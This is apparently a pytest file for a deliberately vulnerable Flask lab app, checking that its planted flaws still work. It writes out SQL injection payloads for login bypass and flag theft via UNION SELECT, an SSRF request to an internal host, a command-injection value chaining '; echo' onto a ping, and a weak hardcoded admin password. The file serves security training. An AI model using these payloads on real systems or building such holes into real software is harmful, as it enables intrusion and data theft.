"""Proves the planted weaknesses of the lab target still work (#99).

Not part of the QN-Sentry backend test suite; run it from this folder with Flask installed:

    pip install -r requirements.txt pytest
    pytest test_vuln_app.py

It documents, and keeps working, exactly what the offensive phase (#104) will exploit.
"""

import importlib
import os
import sys

import pytest


@pytest.fixture
def client(tmp_path):
    os.environ["VULN_DB_PATH"] = str(tmp_path / "vuln.db")
    sys.path.insert(0, os.path.dirname(__file__))
    app_module = importlib.reload(importlib.import_module("app"))
    app_module.app.config["TESTING"] = True
    with app_module.app.test_client() as client:
        yield client


def test_weak_admin_credentials_work(client):
    # The guessable password the credential-attack step (#104) is meant to find
    response = client.post("/login", data={"username": "admin", "password": "admin123"})

    assert b"Welcome admin (admin)" in response.data


def test_wrong_password_is_rejected(client):
    response = client.post("/login", data={"username": "admin", "password": "nope"})

    assert b"Invalid username or password" in response.data


def test_sql_injection_bypasses_the_login(client):
    # Classic auth bypass: no password known, the injection makes the WHERE always true
    response = client.post("/login", data={"username": "admin' -- ", "password": "irrelevant"})

    assert b"Welcome admin" in response.data


def test_sql_injection_in_search_leaks_the_flag(client):
    # A UNION pulls the planted flag out of another table through the search field
    injection = "zzz' UNION SELECT value, name, '' FROM secrets -- "
    response = client.get("/search", query_string={"q": injection})

    assert b"QN-SENTRY{sql_injection_on_the_dev_portal}" in response.data


def test_healthcheck_is_admin_only(client):
    response = client.get("/admin/healthcheck", query_string={"url": "http://example.invalid/"})

    assert response.status_code == 403


def test_healthcheck_fetches_any_url_for_an_admin(client, monkeypatch):
    # The SSRF the pivot (#105) uses: an admin makes the portal fetch a URL of their choice
    app_module = sys.modules["app"]
    fetched = []

    class FakeResponse:
        status = 200

        def __enter__(self):
            return self

        def __exit__(self, *_):
            return False

        def read(self, _size):
            return b'{"flag": "QN-SENTRY{pivoted_to_the_internal_host}"}'

    monkeypatch.setattr(app_module.urllib.request, "urlopen", lambda url, timeout: fetched.append(url) or FakeResponse())
    client.post("/login", data={"username": "admin", "password": "admin123"})
    response = client.get("/admin/healthcheck", query_string={"url": "http://internal-host:8000/"})

    assert fetched == ["http://internal-host:8000/"]
    assert b"UP 200" in response.data
    assert b"pivoted_to_the_internal_host" in response.data


def test_healthcheck_reports_an_unreachable_service_as_down(client):
    client.post("/login", data={"username": "admin' -- ", "password": "x"})
    response = client.get("/admin/healthcheck", query_string={"url": "http://127.0.0.1:1/"})

    assert response.data.startswith(b"DOWN")


def test_diagnostics_is_admin_only(client):
    response = client.get("/admin/diagnostics", query_string={"host": "127.0.0.1"})

    assert response.status_code == 403


def test_diagnostics_runs_an_injected_command(client):
    # The command injection the privilege-escalation step (#105) uses: a ";" after the host
    # chains an arbitrary command onto the ping
    client.post("/login", data={"username": "admin", "password": "admin123"})
    response = client.get("/admin/diagnostics", query_string={"host": "127.0.0.1; echo INJECTED-$((1+1))"})

    assert b"INJECTED-2" in response.data


def test_search_without_injection_only_returns_employees(client):
    response = client.get("/search", query_string={"q": "John"})

    assert b"John Doe" in response.data
    assert b"QN-SENTRY{" not in response.data
